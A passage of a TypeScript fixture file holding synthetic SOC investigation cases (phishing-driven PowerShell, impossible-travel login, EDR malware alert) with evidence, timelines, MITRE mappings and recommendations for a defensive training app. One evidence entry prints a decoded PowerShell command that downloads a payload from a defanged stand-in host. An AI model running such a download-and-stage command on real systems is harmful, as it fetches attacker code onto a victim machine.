import type { LogSource, NistCsfFunction, PortfolioMeta, QueryEntry, SocCase } from '../types'

/**
 * Synthetic demo cases used to exercise the data model and (for now) preview the
 * Cases view. SYNTHETIC DATA ONLY:
 * - IPs are from reserved documentation ranges (TEST-NET-1/2/3, RFC 5737).
 * - Domains use the reserved ".example" TLD and are defanged with [.].
 * - Usernames, mailboxes, and hostnames are invented.
 * - File hashes are obvious placeholders, not real samples.
 * Nothing here is a real indicator of compromise.
 */

const suspiciousPowerShell: SocCase = {
  id: 'case-ps-outlook',
  title: 'Phishing to PowerShell Execution',
  summary:
    'A synthetic finance-themed phishing alert progressed from email delivery to macro execution, Office spawning encoded PowerShell, and a short outbound connection to a TEST-NET host. The analyst confirmed phishing-driven execution, isolated the workstation, mapped the observed behavior to ATT&CK, and escalated because payload execution could not yet be fully ruled out.',
  source: 'edr',
  sourceDetail: 'EDR — endpoint detection & response',
  severity: 'high',
  status: 'investigating',
  owner: 'kim.analyst',
  affectedEntities: [
    {
      id: 'c1-ent-host',
      type: 'host',
      value: 'FIN-WS-014',
      role: 'Affected workstation',
      description: 'Finance department workstation where execution occurred.',
    },
    {
      id: 'c1-ent-user',
      type: 'user',
      value: 'jordan.doe',
      role: 'Logged-on user / mailbox owner',
    },
    {
      id: 'c1-ent-mailbox',
      type: 'mailbox',
      value: 'jordan.doe@training.example',
      role: 'Recipient of the phishing email',
    },
    {
      id: 'c1-ent-proc',
      type: 'process',
      value: 'powershell.exe (PID 6644)',
      role: 'Suspicious child process',
    },
    {
      id: 'c1-ent-ip',
      type: 'ip_address',
      value: '203.0.113.66',
      role: 'Suspected C2 (synthetic, TEST-NET-3)',
    },
    {
      id: 'c1-ent-domain',
      type: 'domain',
      value: 'updates.fake-cdn[.]example',
      role: 'Payload download host (defanged, synthetic)',
    },
    {
      id: 'c1-ent-file',
      type: 'file',
      value: 'Invoice_4471.docm',
      role: 'Malicious macro-enabled attachment (synthetic)',
    },
  ],
  evidence: [
    {
      id: 'c1-ev-email',
      type: 'email',
      title: 'Phishing email with macro attachment',
      detail:
        'Subject "Overdue invoice #4471 — action required". Sender billing@vendor-portal[.]example (spoofed display name). Attachment: Invoice_4471.docm (macro-enabled).',
      source: 'Email gateway quarantine log',
      observedAt: '2026-06-18T09:12:00Z',
      analystNote: 'Finance-themed lure; attachment is a macro-enabled Word document.',
      relatedEntityIds: ['c1-ent-mailbox', 'c1-ent-file'],
    },
    {
      id: 'c1-ev-proctree',
      type: 'process',
      title: 'Outlook/Word spawned PowerShell',
      detail:
        'Process tree: OUTLOOK.EXE -> WINWORD.EXE -> powershell.exe -enc <base64>. Observed on FIN-WS-014.',
      source: 'EDR process telemetry',
      observedAt: '2026-06-18T09:14:05Z',
      analystNote:
        'An Office application spawning PowerShell with an encoded command is a strong execution indicator.',
      relatedEntityIds: ['c1-ent-host', 'c1-ent-proc'],
    },
    {
      id: 'c1-ev-decoded',
      type: 'command',
      title: 'Decoded PowerShell command',
      detail:
        'Decoded -enc payload: Invoke-WebRequest hxxps://updates.fake-cdn[.]example/p/loader.bin -OutFile $env:TEMP\\svc.bin (defanged, synthetic).',
      source: 'EDR command-line capture',
      observedAt: '2026-06-18T09:14:06Z',
      analystNote: 'Encoded command decodes to a remote download attempt to a low-reputation host.',
      relatedEntityIds: ['c1-ent-proc', 'c1-ent-domain'],
    },
    {
      id: 'c1-ev-netconn',
      type: 'network',
      title: 'Outbound connection to suspected C2',
      detail:
        'powershell.exe -> 203.0.113.66:443. ~2 KB sent before the connection was reset. (IP is synthetic TEST-NET-3.)',
      source: 'EDR network telemetry',
      observedAt: '2026-06-18T09:14:08Z',
      analystNote: 'Small outbound beacon; unclear whether a payload was fully retrieved.',
      relatedEntityIds: ['c1-ent-proc', 'c1-ent-ip'],
    },
    {
      id: 'c1-ev-hash',
      type: 'file',
      title: 'Attachment file hash',
      detail:
        'Invoice_4471.docm SHA-256: aa11bb22cc33dd44ee55ff6600112233445566778899aabbccddeeff00112233 (synthetic placeholder hash).',
      source: 'EDR file inventory',
      observedAt: '2026-06-18T09:13:00Z',
      analystNote: 'Hash recorded for hunting; value is synthetic for this exercise.',
      relatedEntityIds: ['c1-ent-file'],
    },
    {
      id: 'c1-ev-containment',
      type: 'log',
      title: 'Endpoint isolation action',
      detail:
        'EDR response log shows FIN-WS-014 was placed into network isolation after triage confirmed Office-spawned PowerShell.',
      source: 'EDR response action log',
      observedAt: '2026-06-18T10:12:00Z',
      analystNote: 'Containment was performed before payload execution could be fully confirmed.',
      relatedEntityIds: ['c1-ent-host'],
    },
  ],
  timeline: [
    {
      id: 'c1-tl-1',
      timestamp: '2026-06-18T09:12:00Z',
      title: 'Phishing email delivered',
      description: 'Finance-themed email with a macro-enabled attachment delivered to jordan.doe.',
      phase: 'attacker_activity',
      relatedEvidenceIds: ['c1-ev-email'],
    },
    {
      id: 'c1-tl-2',
      timestamp: '2026-06-18T09:14:00Z',
      title: 'Attachment opened, macro executed',
      description: 'User opened Invoice_4471.docm and the macro ran.',
      phase: 'attacker_activity',
      relatedEvidenceIds: ['c1-ev-proctree'],
    },
    {
      id: 'c1-tl-3',
      timestamp: '2026-06-18T09:14:05Z',
      title: 'PowerShell spawned from Office',
      description: 'WINWORD spawned powershell.exe with an encoded command.',
      phase: 'attacker_activity',
      relatedEvidenceIds: ['c1-ev-proctree', 'c1-ev-decoded'],
    },
    {
      id: 'c1-tl-4',
      timestamp: '2026-06-18T09:14:08Z',
      title: 'Outbound beacon attempt',
      description: 'PowerShell attempted a payload download and connected to 203.0.113.66.',
      phase: 'attacker_activity',
      relatedEvidenceIds: ['c1-ev-decoded', 'c1-ev-netconn'],
    },
    {
      id: 'c1-tl-5',
      timestamp: '2026-06-18T09:20:00Z',
      title: 'EDR alert raised',
      description: 'Behavioral rule "Office spawning script interpreter" triggered.',
      phase: 'detection',
      relatedEvidenceIds: ['c1-ev-proctree'],
    },
    {
      id: 'c1-tl-6',
      timestamp: '2026-06-18T09:35:00Z',
      title: 'Triage started',
      description: 'Analyst opened the case and began triage.',
      phase: 'analyst_action',
    },
    {
      id: 'c1-tl-7',
      timestamp: '2026-06-18T10:12:00Z',
      title: 'Workstation isolated',
      description: 'FIN-WS-014 was isolated while the analyst validated whether a payload completed execution.',
      phase: 'containment',
      relatedEvidenceIds: ['c1-ev-containment'],
    },
  ],
  analystQuestions: [
    {
      id: 'c1-q-1',
      question: 'Did the macro actually execute, or was it blocked by policy?',
      status: 'answered',
      answer: 'It executed; macro/ASR policy was not enforced on this host.',
      rationale: 'Process telemetry shows WINWORD spawning powershell.exe.',
      createdAt: '2026-06-18T09:36:00Z',
      answeredAt: '2026-06-18T09:50:00Z',
    },
    {
      id: 'c1-q-2',
      question: 'Was the remote payload successfully downloaded and executed?',
      status: 'open',
      rationale: 'Only ~2 KB observed outbound before reset; no on-disk payload confirmed yet.',
      createdAt: '2026-06-18T09:40:00Z',
    },
    {
      id: 'c1-q-3',
      question: 'Are other endpoints showing the same Office-spawns-PowerShell pattern?',
      status: 'answered',
      answer: 'No matching executions were found outside FIN-WS-014 during the initial hunt window.',
      rationale: 'The first fleet-wide hunt did not identify the same parent/child process pattern elsewhere.',
      createdAt: '2026-06-18T10:05:00Z',
      answeredAt: '2026-06-18T11:10:00Z',
    },
  ],
  findings: [
    {
      id: 'c1-f-1',
      title: 'Phishing-driven macro execution',
      description:
        'A finance-themed phishing email led the user to open a macro-enabled document that executed code.',
      confidence: 'high',
      category: 'malicious_activity',
      severity: 'high',
      status: 'confirmed',
      relatedEvidenceIds: ['c1-ev-email', 'c1-ev-proctree'],
      relatedTimelineEventIds: ['c1-tl-1', 'c1-tl-2', 'c1-tl-3'],
    },
    {
      id: 'c1-f-2',
      title: 'PowerShell attempted remote payload retrieval',
      description:
        'The spawned PowerShell decoded to a remote download and beaconed to a low-reputation host; full compromise is not yet confirmed.',
      confidence: 'medium',
      category: 'malicious_activity',
      severity: 'high',
      status: 'confirmed',
      relatedEvidenceIds: ['c1-ev-decoded', 'c1-ev-netconn'],
      relatedTimelineEventIds: ['c1-tl-3', 'c1-tl-4'],
    },
  ],
  mitreMappings: [
    {
      id: 'c1-mt-1',
      tactic: 'Initial Access',
      techniqueId: 'T1566.001',
      techniqueName: 'Phishing: Spearphishing Attachment',
      rationale: 'A malicious macro-enabled attachment was delivered via an email lure.',
      confidence: 'high',
      relatedFindingIds: ['c1-f-1'],
      relatedEvidenceIds: ['c1-ev-email'],
    },
    {
      id: 'c1-mt-2',
      tactic: 'Execution',
      techniqueId: 'T1204.002',
      techniqueName: 'User Execution: Malicious File',
      rationale: 'The user opened the attachment, triggering macro execution.',
      confidence: 'high',
      relatedFindingIds: ['c1-f-1'],
      relatedEvidenceIds: ['c1-ev-proctree'],
    },
    {
      id: 'c1-mt-3',
      tactic: 'Execution',
      techniqueId: 'T1059.001',
      techniqueName: 'Command and Scripting Interpreter: PowerShell',
      rationale: 'An encoded PowerShell command executed from an Office parent process.',
      confidence: 'high',
      relatedFindingIds: ['c1-f-1', 'c1-f-2'],
      relatedEvidenceIds: ['c1-ev-proctree', 'c1-ev-decoded'],
    },
    {
      id: 'c1-mt-4',
      tactic: 'Command and Control',
      techniqueId: 'T1105',
      techniqueName: 'Ingress Tool Transfer',
      rationale: 'PowerShell attempted to download a remote payload over HTTPS.',
      confidence: 'medium',
      relatedFindingIds: ['c1-f-2'],
      relatedEvidenceIds: ['c1-ev-decoded', 'c1-ev-netconn'],
    },
  ],
  recommendations: [
    {
      id: 'c1-rec-1',
      title: 'Isolate FIN-WS-014',
      description:
        'Manually isolate the host from the network pending confirmation that no payload executed.',
      priority: 'high',
      category: 'containment',
      status: 'completed',
    },
    {
      id: 'c1-rec-2',
      title: 'Reset credentials for jordan.doe',
      description: 'Force a password reset and revoke active sessions as a precaution.',
      priority: 'high',
      category: 'recovery',
      status: 'in_progress',
    },
    {
      id: 'c1-rec-3',
      title: 'Block indicators at the perimeter',
      description: 'Block 203.0.113.66 and updates.fake-cdn[.]example at the proxy/firewall.',
      priority: 'medium',
      category: 'containment',
      status: 'in_progress',
    },
    {
      id: 'c1-rec-4',
      title: 'Fleet-wide hunt',
      description: 'Hunt for Office processes spawning script interpreters across all endpoints.',
      priority: 'medium',
      category: 'monitoring',
      status: 'completed',
    },
  ],
  closure: {
    verdict: 'true_positive',
    closureStatus: 'escalated',
    rationale:
      'Phishing-driven macro execution led to an encoded PowerShell download attempt; treated as a confirmed intrusion attempt pending payload confirmation.',
    recommendedAction:
      'Keep the host isolated, confirm whether a payload executed, and reset jordan.doe credentials.',
    impactSummary:
      'A single finance workstation is affected; no confirmed data loss yet. Escalated to incident response.',
  },
  createdAt: '2026-06-18T09:35:00Z',
  updatedAt: '2026-06-19T14:20:00Z',
}

const impossibleTravel: SocCase = {
  id: 'case-impossible-travel',
  title: 'Impossible Travel / Suspicious Login',
  summary:
    'A synthetic impossible-travel alert fired after one account signed in from Tallinn and then a Frankfurt IP 17 minutes later. The analyst correlated the second IP to documented VPN egress, verified MFA details, reviewed post-login activity, confirmed the user had connected to VPN, and closed the case as a benign true positive.',
  source: 'identity_provider',
  sourceDetail: 'Cloud identity provider sign-in risk',
  severity: 'medium',
  status: 'closed',
  owner: 'rivera.analyst',
  affectedEntities: [
    {
      id: 'c2-ent-user',
      type: 'user',
      value: 'maria.santos',
      role: 'Account flagged for impossible travel',
    },
    {
      id: 'c2-ent-account',
      type: 'cloud_account',
      value: 'maria.santos@training.example',
      role: 'Cloud identity',
    },
    {
      id: 'c2-ent-ip-1',
      type: 'ip_address',
      value: '198.51.100.23',
      role: 'First sign-in IP — Tallinn, EE (synthetic TEST-NET-2)',
    },
    {
      id: 'c2-ent-ip-2',
      type: 'ip_address',
      value: '203.0.113.140',
      role: 'Second sign-in IP — Frankfurt, DE (corporate VPN egress, synthetic)',
    },
  ],
  evidence: [
    {
      id: 'c2-ev-signin1',
      type: 'authentication',
      title: 'First successful sign-in (Tallinn)',
      detail:
        'maria.santos signed in from 198.51.100.23, geo Tallinn EE; MFA satisfied; device compliant.',
      source: 'Identity provider sign-in logs',
      observedAt: '2026-06-19T08:02:00Z',
      analystNote: 'Normal morning sign-in from the expected location.',
      relatedEntityIds: ['c2-ent-user', 'c2-ent-ip-1'],
    },
    {
      id: 'c2-ev-signin2',
      type: 'authentication',
      title: 'Second sign-in flagged impossible travel (Frankfurt)',
      detail:
        'Sign-in from 203.0.113.140, geo Frankfurt DE, 17 minutes after the Tallinn sign-in; risk detection "impossible travel"; MFA satisfied.',
      source: 'Identity provider risk detections',
      observedAt: '2026-06-19T08:19:00Z',
      analystNote: 'Geo distance versus elapsed time is physically implausible — needs explanation.',
      relatedEntityIds: ['c2-ent-user', 'c2-ent-ip-2'],
    },
    {
      id: 'c2-ev-vpn',
      type: 'network',
      title: 'VPN egress range match',
      detail: '203.0.113.140 falls within the documented corporate VPN egress range (Frankfurt POP).',
      source: 'Network team VPN egress inventory',
      observedAt: '2026-06-19T08:55:00Z',
      analystNote: 'Explains the apparent geo jump — VPN egress, not attacker travel.',
      relatedEntityIds: ['c2-ent-ip-2'],
    },
    {
      id: 'c2-ev-mfa',
      type: 'authentication',
      title: 'MFA satisfied on both sign-ins',
      detail:
        'Both sign-ins completed number-matching MFA from the registered authenticator; no MFA-fatigue pattern.',
      source: 'Identity provider authentication details',
      observedAt: '2026-06-19T08:20:00Z',
      analystNote: 'No signs of MFA bombing or token theft.',
      relatedEntityIds: ['c2-ent-user'],
    },
    {
      id: 'c2-ev-postlogin',
      type: 'log',
      title: 'No anomalous post-login activity',
      detail:
        'No mailbox-rule changes, mass downloads, or privileged role changes in the 24h after sign-in.',
      source: 'Audit logs',
      observedAt: '2026-06-19T09:30:00Z',
      analystNote: 'Absence of follow-on activity supports the benign explanation.',
      relatedEntityIds: ['c2-ent-account'],
    },
    {
      id: 'c2-ev-user-confirm',
      type: 'note',
      title: 'User confirmed VPN session',
      detail:
        'Analyst contacted the user through an internal support channel; user confirmed they connected to the corporate VPN before opening cloud apps. Synthetic note only.',
      source: 'Analyst contact note',
      observedAt: '2026-06-19T09:05:00Z',
      analystNote: 'Human confirmation supports the VPN explanation but is not the only evidence used.',
      relatedEntityIds: ['c2-ent-user', 'c2-ent-ip-2'],
    },
  ],
  timeline: [
    {
      id: 'c2-tl-1',
      timestamp: '2026-06-19T08:02:00Z',
      title: 'Sign-in from Tallinn',
      description: 'Successful MFA sign-in from 198.51.100.23.',
      phase: 'other',
      relatedEvidenceIds: ['c2-ev-signin1'],
    },
    {
      id: 'c2-tl-2',
      timestamp: '2026-06-19T08:19:00Z',
      title: 'Sign-in from Frankfurt (flagged)',
      description: 'Successful MFA sign-in from 203.0.113.140; impossible-travel risk raised.',
      phase: 'other',
      relatedEvidenceIds: ['c2-ev-signin2'],
    },
    {
      id: 'c2-tl-3',
      timestamp: '2026-06-19T08:25:00Z',
      title: 'Risk alert generated',
      description: 'Identity provider raised an impossible-travel alert for maria.santos.',
      phase: 'detection',
      relatedEvidenceIds: ['c2-ev-signin2'],
    },
    {
      id: 'c2-tl-4',
      timestamp: '2026-06-19T08:55:00Z',
      title: 'IP correlated to VPN egress',
      description: 'Analyst matched the Frankfurt IP to the corporate VPN egress range.',
      phase: 'analyst_action',
      relatedEvidenceIds: ['c2-ev-vpn'],
    },
    {
      id: 'c2-tl-5',
      timestamp: '2026-06-19T09:05:00Z',
      title: 'User confirmed VPN use',
      description: 'User confirmed the suspicious location was caused by a corporate VPN session.',
      phase: 'analyst_action',
      relatedEvidenceIds: ['c2-ev-user-confirm'],
    },
    {
      id: 'c2-tl-6',
      timestamp: '2026-06-19T09:30:00Z',
      title: 'Audit review found no follow-on abuse',
      description: 'Analyst reviewed mailbox, file access, and role-change activity after the flagged login.',
      phase: 'analyst_action',
      relatedEvidenceIds: ['c2-ev-postlogin'],
    },
  ],
  analystQuestions: [
    {
      id: 'c2-q-1',
      question: 'Is 203.0.113.140 a known corporate VPN egress IP?',
      status: 'answered',
      answer: 'Yes — it is within the documented Frankfurt VPN egress range.',
      rationale: 'Confirmed against the network team VPN egress inventory.',
      createdAt: '2026-06-19T08:30:00Z',
      answeredAt: '2026-06-19T08:55:00Z',
    },
    {
      id: 'c2-q-2',
      question: 'Did MFA legitimately succeed on both sign-ins?',
      status: 'answered',
      answer: 'Yes — both used the registered authenticator with number matching.',
      rationale: 'Authentication-detail logs show no fatigue/bombing pattern.',
      createdAt: '2026-06-19T08:32:00Z',
      answeredAt: '2026-06-19T08:45:00Z',
    },
    {
      id: 'c2-q-3',
      question: 'Was there any anomalous activity after the flagged sign-in?',
      status: 'answered',
      answer: 'No — no mailbox rules, mass downloads, or role changes.',
      rationale: 'Audit logs reviewed for the following 24h.',
      createdAt: '2026-06-19T08:35:00Z',
      answeredAt: '2026-06-19T09:30:00Z',
    },
    {
      id: 'c2-q-4',
      question: 'Should this alert remain open as a suspected account compromise?',
      status: 'answered',
      answer: 'No. The evidence supports a benign VPN-driven impossible-travel alert.',
      rationale: 'VPN egress match, clean MFA, user confirmation, and clean audit review all support benign closure.',
      createdAt: '2026-06-19T09:32:00Z',
      answeredAt: '2026-06-19T09:40:00Z',
    },
  ],
  findings: [
    {
      id: 'c2-f-1',
      title: 'Geo jump explained by corporate VPN',
      description:
        'The second sign-in originated from a corporate VPN egress IP, accounting for the impossible-travel distance.',
      confidence: 'high',
      category: 'benign',
      severity: 'low',
      status: 'confirmed',
      relatedEvidenceIds: ['c2-ev-signin2', 'c2-ev-vpn'],
      relatedTimelineEventIds: ['c2-tl-2', 'c2-tl-4', 'c2-tl-5'],
    },
    {
      id: 'c2-f-2',
      title: 'No indicators of account compromise',
      description:
        'MFA was satisfied legitimately and no anomalous post-login activity was observed.',
      confidence: 'high',
      category: 'benign',
      severity: 'informational',
      status: 'confirmed',
      relatedEvidenceIds: ['c2-ev-mfa', 'c2-ev-postlogin', 'c2-ev-user-confirm'],
      relatedTimelineEventIds: ['c2-tl-5', 'c2-tl-6'],
    },
  ],
  mitreMappings: [
    {
      id: 'c2-mt-1',
      tactic: 'Initial Access',
      techniqueId: 'T1078',
      techniqueName: 'Valid Accounts',
      rationale:
        'Considered because impossible-travel can indicate stolen-credential use; ruled out after evidence showed legitimate VPN egress and clean MFA.',
      confidence: 'low',
      relatedFindingIds: ['c2-f-1', 'c2-f-2'],
      relatedEvidenceIds: ['c2-ev-signin2', 'c2-ev-vpn'],
    },
  ],
  recommendations: [
    {
      id: 'c2-rec-1',
      title: 'Allowlist documented VPN egress ranges',
      description:
        'Add corporate VPN egress IPs to the impossible-travel known-network list to reduce false positives.',
      priority: 'medium',
      category: 'prevention',
      status: 'proposed',
    },
    {
      id: 'c2-rec-2',
      title: 'Maintain VPN egress documentation',
      description: 'Keep the VPN egress IP inventory current and accessible to triage analysts.',
      priority: 'low',
      category: 'monitoring',
      status: 'in_progress',
    },
    {
      id: 'c2-rec-3',
      title: 'Document benign true positive rationale',
      description:
        'Attach the VPN, MFA, user-confirmation, and audit-review evidence to the alert record for future tuning review.',
      priority: 'low',
      category: 'prevention',
      status: 'completed',
    },
  ],
  closure: {
    verdict: 'benign_true_positive',
    closureStatus: 'closed',
    rationale:
      'The Frankfurt IP matched the documented VPN egress range, MFA was satisfied on both sign-ins, and no anomalous post-login activity was found.',
    recommendedAction:
      'Add the corporate VPN egress range to the impossible-travel allowlist to reduce repeat false positives.',
    impactSummary:
      'No account compromise; a benign VPN-driven geo anomaly. No business or security impact.',
    closedAt: '2026-06-19T09:45:00Z',
    closedBy: 'rivera.analyst',
  },
  createdAt: '2026-06-19T08:30:00Z',
  updatedAt: '2026-06-19T09:45:00Z',
}

const malwareEdrAlert: SocCase = {
  id: 'case-malware-edr',
  title: 'Malware / EDR Alert',
  summary:
    'A synthetic EDR alert flagged a masqueraded executable on a developer workstation. The analyst confirmed user execution from Downloads, registry Run-key persistence, and outbound beaconing to TEST-NET infrastructure, then isolated and reimaged the host. A fleet-wide hunt found no additional affected endpoints, supporting true-positive closure with limited impact.',
  source: 'edr',
  sourceDetail: 'EDR — endpoint detection & response',
  severity: 'high',
  status: 'closed',
  owner: 'okafor.analyst',
  affectedEntities: [
    {
      id: 'c3-ent-host',
      type: 'host',
      value: 'DEV-WS-221',
      role: 'Infected developer workstation',
    },
    {
      id: 'c3-ent-user',
      type: 'user',
      value: 'samir.haddad',
      role: 'Logged-on user',
    },
    {
      id: 'c3-ent-file',
      type: 'file',
      value: 'svchost-update.exe',
      role: 'Malicious dropper (synthetic)',
    },
    {
      id: 'c3-ent-proc',
      type: 'process',
      value: 'svchost-update.exe (PID 7820)',
      role: 'Malicious process',
    },
    {
      id: 'c3-ent-ip',
      type: 'ip_address',
      value: '203.0.113.200',
      role: 'Suspected C2 (synthetic, TEST-NET-3)',
    },
    {
      id: 'c3-ent-domain',
      type: 'domain',
      value: 'cdn-sync.fake-malware[.]example',
      role: 'C2 domain (defanged, synthetic)',
    },
  ],
  evidence: [
    {
      id: 'c3-ev-detection',
      type: 'file',
      title: 'EDR malware detection',
      detail:
        'EDR flagged svchost-update.exe as Trojan:Win32/Synthetic on DEV-WS-221; action: quarantine after execution.',
      source: 'EDR detections',
      observedAt: '2026-06-20T13:42:00Z',
      analystNote: 'High-severity malware verdict on a non-system path executable masquerading as svchost.',
      relatedEntityIds: ['c3-ent-host', 'c3-ent-file'],
    },
    {
      id: 'c3-ev-hash',
      type: 'file',
      title: 'Malicious file hash',
      detail:
        'svchost-update.exe SHA-256: ff00ee11dd22cc33bb44aa5566778899001122334455667788990011223344ff (synthetic placeholder hash).',
      source: 'EDR file inventory',
      observedAt: '2026-06-20T13:42:30Z',
      analystNote: 'Hash recorded for blocking and fleet-wide hunting; value is synthetic.',
      relatedEntityIds: ['c3-ent-file'],
    },
    {
      id: 'c3-ev-proctree',
      type: 'process',
      title: 'Execution and process tree',
      detail:
        'explorer.exe -> svchost-update.exe (PID 7820) executed from C:\\Users\\samir.haddad\\Downloads\\.',
      source: 'EDR process telemetry',
      observedAt: '2026-06-20T13:40:10Z',
      analystNote: 'Executed from a user Downloads folder, not a system path — inconsistent with a real svchost.',
      relatedEntityIds: ['c3-ent-host', 'c3-ent-proc'],
    },
    {
      id: 'c3-ev-persistence',
      type: 'registry',
      title: 'Registry run-key persistence',
      detail:
        'User Run key named Updater set to the dropper path for persistence.',
      source: 'EDR registry telemetry',
      observedAt: '2026-06-20T13:40:25Z',
      analystNote: 'Classic autostart persistence via a Run key.',
      relatedEntityIds: ['c3-ent-host', 'c3-ent-proc'],
    },
    {
      id: 'c3-ev-network',
      type: 'network',
      title: 'Outbound C2 beacon',
      detail:
        'svchost-update.exe -> 203.0.113.200:443 (cdn-sync.fake-malware[.]example), periodic ~1 KB beacons. (IP is synthetic TEST-NET-3.)',
      source: 'EDR network telemetry',
      observedAt: '2026-06-20T13:41:00Z',
      analystNote: 'Regular small outbound beacons consistent with command-and-control.',
      relatedEntityIds: ['c3-ent-proc', 'c3-ent-ip', 'c3-ent-domain'],
    },
    {
      id: 'c3-ev-hunt',
      type: 'log',
      title: 'Fleet-wide hash and persistence hunt',
      detail:
        'EDR advanced hunt found no other hosts with the placeholder hash, svchost-update.exe path, or matching HKCU Run-key value.',
      source: 'EDR advanced hunt',
      observedAt: '2026-06-20T14:35:00Z',
      analystNote: 'Scope check supports single-host containment.',
      relatedEntityIds: ['c3-ent-file'],
    },
    {
      id: 'c3-ev-reimage',
      type: 'note',
      title: 'Reimage completed',
      detail:
        'Endpoint support ticket records DEV-WS-221 reimaged from a known-good baseline and returned to inventory after validation. Synthetic ticket note only.',
      source: 'Endpoint support ticket',
      observedAt: '2026-06-20T15:05:00Z',
      analystNote: 'Recovery action completed after isolation.',
      relatedEntityIds: ['c3-ent-host'],
    },
  ],
  timeline: [
    {
      id: 'c3-tl-1',
      timestamp: '2026-06-20T13:38:00Z',
      title: 'File written to disk',
      description: 'svchost-update.exe written to the user Downloads folder (from an unapproved download).',
      phase: 'attacker_activity',
      relatedEvidenceIds: ['c3-ev-proctree'],
    },
    {
      id: 'c3-tl-2',
      timestamp: '2026-06-20T13:40:10Z',
      title: 'Malware executed',
      description: 'The dropper was executed by the user.',
      phase: 'attacker_activity',
      relatedEvidenceIds: ['c3-ev-proctree'],
    },
    {
      id: 'c3-tl-3',
      timestamp: '2026-06-20T13:40:25Z',
      title: 'Persistence established',
      description: 'A registry Run key was created to survive reboot.',
      phase: 'attacker_activity',
      relatedEvidenceIds: ['c3-ev-persistence'],
    },
    {
      id: 'c3-tl-4',
      timestamp: '2026-06-20T13:41:00Z',
      title: 'C2 beacon started',
      description: 'The process began beaconing to 203.0.113.200.',
      phase: 'attacker_activity',
      relatedEvidenceIds: ['c3-ev-network'],
    },
    {
      id: 'c3-tl-5',
      timestamp: '2026-06-20T13:42:00Z',
      title: 'EDR detection and quarantine',
      description: 'EDR detected and quarantined the executable.',
      phase: 'detection',
      relatedEvidenceIds: ['c3-ev-detection'],
    },
    {
      id: 'c3-tl-6',
      timestamp: '2026-06-20T14:05:00Z',
      title: 'Host isolated',
      description: 'Analyst isolated DEV-WS-221 and began remediation.',
      phase: 'containment',
      relatedEvidenceIds: ['c3-ev-detection'],
    },
    {
      id: 'c3-tl-7',
      timestamp: '2026-06-20T14:35:00Z',
      title: 'Fleet-wide hunt completed',
      description: 'Analyst found no other endpoints with the same hash, path, or persistence indicator.',
      phase: 'analyst_action',
      relatedEvidenceIds: ['c3-ev-hunt'],
    },
    {
      id: 'c3-tl-8',
      timestamp: '2026-06-20T15:05:00Z',
      title: 'Workstation reimaged',
      description: 'DEV-WS-221 was rebuilt from a known-good image after containment.',
      phase: 'containment',
      relatedEvidenceIds: ['c3-ev-reimage'],
    },
  ],
  analystQuestions: [
    {
      id: 'c3-q-1',
      question: 'Is the file hash known-malicious in threat intel?',
      status: 'answered',
      answer: 'Yes — the hash matches a known commodity trojan family (synthetic).',
      rationale: 'EDR verdict plus internal threat-intel match.',
      createdAt: '2026-06-20T13:50:00Z',
      answeredAt: '2026-06-20T14:00:00Z',
    },
    {
      id: 'c3-q-2',
      question: 'Did the malware execute and persist?',
      status: 'answered',
      answer: 'Yes — it executed and created a registry Run key before being quarantined.',
      rationale: 'Process telemetry and the Run-key evidence confirm execution and persistence.',
      createdAt: '2026-06-20T13:52:00Z',
      answeredAt: '2026-06-20T14:02:00Z',
    },
    {
      id: 'c3-q-3',
      question: 'Was any data exfiltrated over the C2 channel?',
      status: 'answered',
      answer: 'No evidence of bulk data transfer; only small periodic beacons before quarantine.',
      rationale: 'Network telemetry shows ~1 KB beacons, no large outbound transfers.',
      createdAt: '2026-06-20T13:55:00Z',
      answeredAt: '2026-06-20T14:10:00Z',
    },
    {
      id: 'c3-q-4',
      question: 'Did the same malware appear on any other endpoints?',
      status: 'answered',
      answer: 'No. A fleet-wide hunt found no matching hash, path, or persistence value.',
      rationale: 'EDR advanced hunt results scoped the incident to one workstation.',
      createdAt: '2026-06-20T14:20:00Z',
      answeredAt: '2026-06-20T14:35:00Z',
    },
  ],
  findings: [
    {
      id: 'c3-f-1',
      title: 'Malware executed and established persistence',
      description:
        'A malicious dropper executed on DEV-WS-221 and created a registry Run key for persistence before EDR quarantine.',
      confidence: 'high',
      category: 'malicious_activity',
      severity: 'high',
      status: 'confirmed',
      relatedEvidenceIds: ['c3-ev-detection', 'c3-ev-proctree', 'c3-ev-persistence'],
      relatedTimelineEventIds: ['c3-tl-2', 'c3-tl-3'],
    },
    {
      id: 'c3-f-2',
      title: 'Outbound command-and-control established',
      description: 'The process beaconed to a low-reputation host; no large data transfer observed before containment.',
      confidence: 'high',
      category: 'malicious_activity',
      severity: 'medium',
      status: 'confirmed',
      relatedEvidenceIds: ['c3-ev-network'],
      relatedTimelineEventIds: ['c3-tl-4'],
    },
    {
      id: 'c3-f-3',
      title: 'No evidence of spread beyond one workstation',
      description:
        'Fleet-wide hunting found no additional endpoints with the same executable hash, suspicious path, or Run-key persistence.',
      confidence: 'medium',
      category: 'benign',
      severity: 'low',
      status: 'confirmed',
      relatedEvidenceIds: ['c3-ev-hunt'],
      relatedTimelineEventIds: ['c3-tl-7'],
    },
  ],
  mitreMappings: [
    {
      id: 'c3-mt-1',
      tactic: 'Execution',
      techniqueId: 'T1204.002',
      techniqueName: 'User Execution: Malicious File',
      rationale: 'The user executed the malicious dropper from the Downloads folder.',
      confidence: 'high',
      relatedFindingIds: ['c3-f-1'],
      relatedEvidenceIds: ['c3-ev-proctree'],
    },
    {
      id: 'c3-mt-2',
      tactic: 'Persistence',
      techniqueId: 'T1547.001',
      techniqueName: 'Registry Run Keys / Startup Folder',
      rationale: 'A HKCU Run key was created to persist the dropper.',
      confidence: 'high',
      relatedFindingIds: ['c3-f-1'],
      relatedEvidenceIds: ['c3-ev-persistence'],
    },
    {
      id: 'c3-mt-3',
      tactic: 'Command and Control',
      techniqueId: 'T1071.001',
      techniqueName: 'Application Layer Protocol: Web Protocols',
      rationale: 'The process beaconed to a remote host over HTTPS.',
      confidence: 'high',
      relatedFindingIds: ['c3-f-2'],
      relatedEvidenceIds: ['c3-ev-network'],
    },
  ],
  recommendations: [
    {
      id: 'c3-rec-1',
      title: 'Isolate and reimage DEV-WS-221',
      description: 'Host isolated; rebuild from a known-good image and restore from backup.',
      priority: 'high',
      category: 'recovery',
      status: 'completed',
    },
    {
      id: 'c3-rec-2',
      title: 'Block indicators at the perimeter',
      description: 'Block the file hash, 203.0.113.200, and cdn-sync.fake-malware[.]example.',
      priority: 'high',
      category: 'containment',
      status: 'completed',
    },
    {
      id: 'c3-rec-3',
      title: 'Fleet-wide hash hunt',
      description: 'Hunt for the dropper hash and the Run-key persistence across all endpoints.',
      priority: 'medium',
      category: 'monitoring',
